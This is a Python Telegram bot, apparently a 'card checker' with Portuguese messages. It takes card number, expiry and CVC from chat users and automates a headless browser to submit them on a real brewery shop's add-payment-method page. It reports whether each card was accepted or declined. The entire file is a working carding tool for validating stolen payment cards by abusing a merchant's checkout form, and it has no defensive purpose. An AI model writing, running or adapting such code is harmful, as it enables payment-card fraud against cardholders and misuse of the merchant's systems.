import telebot
import time
import os
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By

BOT_TOKEN = os.environ.get("BOT_TOKEN")

bot = telebot.TeleBot(BOT_TOKEN)

def check_card(card_input):
    try:
        partes = [x.strip() for x in card_input.split('|', 3)]
        if len(partes) < 4:
            return "Formato invalido! Use: numero|mes|ano|cvc"
        
        card, mes, ano, cvc = partes
        mes = mes.zfill(2)
        ano = ano[-2:]

        options = Options()
        options.add_argument("--headless=new")
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-gpu")

        driver = webdriver.Chrome(options=options)
        driver.get("https://shop.wiseacrebrew.com/account/add-payment-method/")
        time.sleep(6)

        for _ in range(2):
            iframes = driver.find_elements(By.TAG_NAME, "iframe")
            if iframes:
                driver.switch_to.frame(iframes[0])
                time.sleep(2)

        driver.execute_script(f"""
            document.querySelectorAll('input').forEach(i => {{
                let l = (i.getAttribute('aria-label')||'').toLowerCase();
                if(l.includes('card')) i.value='{card}';
                if(l.includes('exp')||l.includes('mm')) i.value='{mes}{ano}';
                if(l.includes('cvc')) i.value='{cvc}';
                i.dispatchEvent(new Event('input',{{bubbles:true}}));
            }});
        """)

        driver.switch_to.default_content()
        time.sleep(3)

        try:
            btn = driver.find_element(By.XPATH, "//button[@type='submit']")
            driver.execute_script("arguments[0].click();", btn)
        except:
            pass

        time.sleep(7)
        page = driver.page_source.lower()
        driver.quit()

        if any(x in page for x in ["success","saved","adicionado"]):
            return "SUCCESS"
        elif any(x in page for x in ["declined","failed","your card was declined"]):
            return "DECLINED"
        else:
            return "UNKNOWN"

    except Exception as e:
        return f"Erro: {str(e)[:80]}"

@bot.message_handler(commands=['start'])
def start(m):
    bot.reply_to(m, "Checker Wiseacre\n\nEnvie: numero|mes|ano|cvc")

@bot.message_handler(func=lambda m: True)
def verificar(m):
    msg = bot.reply_to(m, "Verificando cartao...")
    resultado = check_card(m.text)
    bot.edit_message_text(resultado, m.chat.id, msg.message_id)

print("Bot iniciado!")
bot.infinity_polling(timeout=60)
